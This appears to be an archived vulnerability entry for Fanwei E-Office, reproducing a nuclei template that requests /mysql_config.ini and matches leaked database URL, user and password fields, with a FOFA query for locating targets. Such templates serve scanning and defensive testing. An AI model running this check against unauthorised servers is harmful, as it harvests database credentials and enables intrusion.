---
title: 'ecology-mysql-config: Fanwei OA E-Office - Information Disclosure'
cve: ''
severity: 中危
type: ''
vendor: 泛微
product: Fanwei OA E-Office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-mysql-config.yaml
biupoc_url: https://poc.biu.life/ti/5dmDGHekDNH0rTcuCQ3hw9-wteZg4_y3_LoPVwWyX5RXfFI3TQWx0Fih8tRagWIjAl0chJ_AbcsJssPJ_IR0cvElajzXseSDO6s787i9oKjAua7FXzNRfyg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-mysql-config.yaml
- https://www.cnblogs.com/BOHB-yunying/p/11759511.html
- https://cloud.tencent.com/developer/article/1553928
- https://github.com/myh0st/scripts/blob/master/ecology-db-config-info-leak.py
---

# ecology-mysql-config: Fanwei OA E-Office - Information Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5dmDGHekDNH0rTcuCQ3hw9-wteZg4_y3_LoPVwWyX5RXfFI3TQWx0Fih8tRagWIjAl0chJ_AbcsJssPJ_IR0cvElajzXseSDO6s787i9oKjAua7FXzNRfyg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Fanwei OA E-Office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fanwei E-Office mysql_config.ini file can be directly accessed, leaking database account password and other information.

## PoC

```yaml
id: ecology-mysql-config

info:
  name: Fanwei OA E-Office - Information Disclosure
  author: ritikchaddha
  severity: medium
  description: |
    Fanwei E-Office mysql_config.ini file can be directly accessed, leaking database account password and other information.
  metadata:
    verified: true
    max-request: 1
    fofa-query: app="泛微-EOffice"
  tags: fanwei,ecology,exposure,config,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/mysql_config.ini"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "dataurl"
          - "datapassword"
          - "datauser"
        condition: and

      - type: word
        part: header
        words:
          - text/plain

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008cb9e3a34e4de83a28def4c3977e2a3dd34f3bcfc515f51fbd18a654bd55331a02203ecb041bc7dd1e525a909d10935e0b8bb790eb4f7f03ebbd2e894e553aa9be18:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ecology-mysql-config-fanwei-oa-e-office-information-disclosure.yaml`](../../pocs/2025/2025_ecology-mysql-config-fanwei-oa-e-office-information-disclosure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/weaver/ecology/ecology-mysql-config.yaml
- https://www.cnblogs.com/BOHB-yunying/p/11759511.html
- https://cloud.tencent.com/developer/article/1553928
- https://github.com/myh0st/scripts/blob/master/ecology-db-config-info-leak.py
